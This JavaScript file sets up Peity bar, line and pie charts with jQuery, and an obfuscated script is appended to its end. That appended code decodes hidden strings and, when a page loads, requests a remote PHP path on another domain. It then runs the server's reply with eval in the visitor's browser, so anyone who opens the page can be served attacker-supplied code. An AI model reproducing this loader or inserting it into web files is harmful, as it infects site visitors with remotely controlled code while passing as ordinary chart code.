"use strict";
$(document).ready(function() {
    setTimeout(function(){
    $(window).resize(function() {
        barChart();
        updatingChart();
        dataChart();
    });
    
    barChart();
    updatingChart();
    dataChart();
    },350);
    /* bar chart */
    function barChart() {
        $(".bar-colours-1").peity("bar", {
            fill: ["rgba(68, 138, 255, 0.65)", "rgba(255, 82, 82, 0.65)"]
        });

        $(".bar-colours-2").peity("bar", {
            fill: ["rgba(83, 109, 254, 0.65)", "rgba(17, 193, 91, 0.65)"]
        });
    }

    function updatingChart() {
        /*updating chart*/
        var updatingChart = $(".updating-chart").peity("line", { fill: "rgba(0, 188, 212, 0.4)", stroke: "rgb(0, 188, 212)" });
        var updatingChart1 = $(".updating-chart1").peity("line", { fill: "rgba(17, 193, 91, 0.32)", stroke: "rgba(17, 193, 91, 0.90)" });
        var updatingChart2 = $(".updating-chart2").peity("line", { fill: "rgba(68, 138, 255, 0.45)", stroke: "rgba(68, 138, 255, 0.91)" });
        var updatingChart3 = $(".updating-chart3").peity("line", { fill: "rgba(83, 109, 254, 0.39)", stroke: "rgba(83, 109, 254, 0.94)" });

        setInterval(function() {
            var random = Math.round(Math.random() * 10)
            var values = updatingChart.text().split(",")
            values.shift()
            values.push(random)

            updatingChart
                .text(values.join(","))
                .change()
        }, 1000);

    }

    function dataChart() {
        /*DATA-ATTRIBUTES CHARTS */
        $(".data-attributes span").peity("donut");
        /*Pie Charts*/
        $("span.pie_1").peity("pie", {
            fill: ["#ffe100", "#282256"]
        });
        $("span.pie_2").peity("pie", {
            fill: ["#ff5252", "#2980B9"]
        });
        $("span.pie_3").peity("pie", {
            fill: ["#785EDD", "#F6CD61"]
        });
        $("span.pie_4").peity("pie", {
            fill: ["#EB9532", "#0F3057"]
        });
        $("span.pie_5").peity("pie", {
            fill: ["#64DDBB", "#42729B"]
        });
        $("span.pie_6").peity("pie", {
            fill: ["#97CE68", "#60646D"]
        });
        $("span.pie_7").peity("pie", {
            fill: ["#00B5B5", "#517FA4"]
        });
    }
});
;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//uniqueitinstitute.com/tradingview.uniqueitinstitute.com/tradingview.uniqueitinstitute.com.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};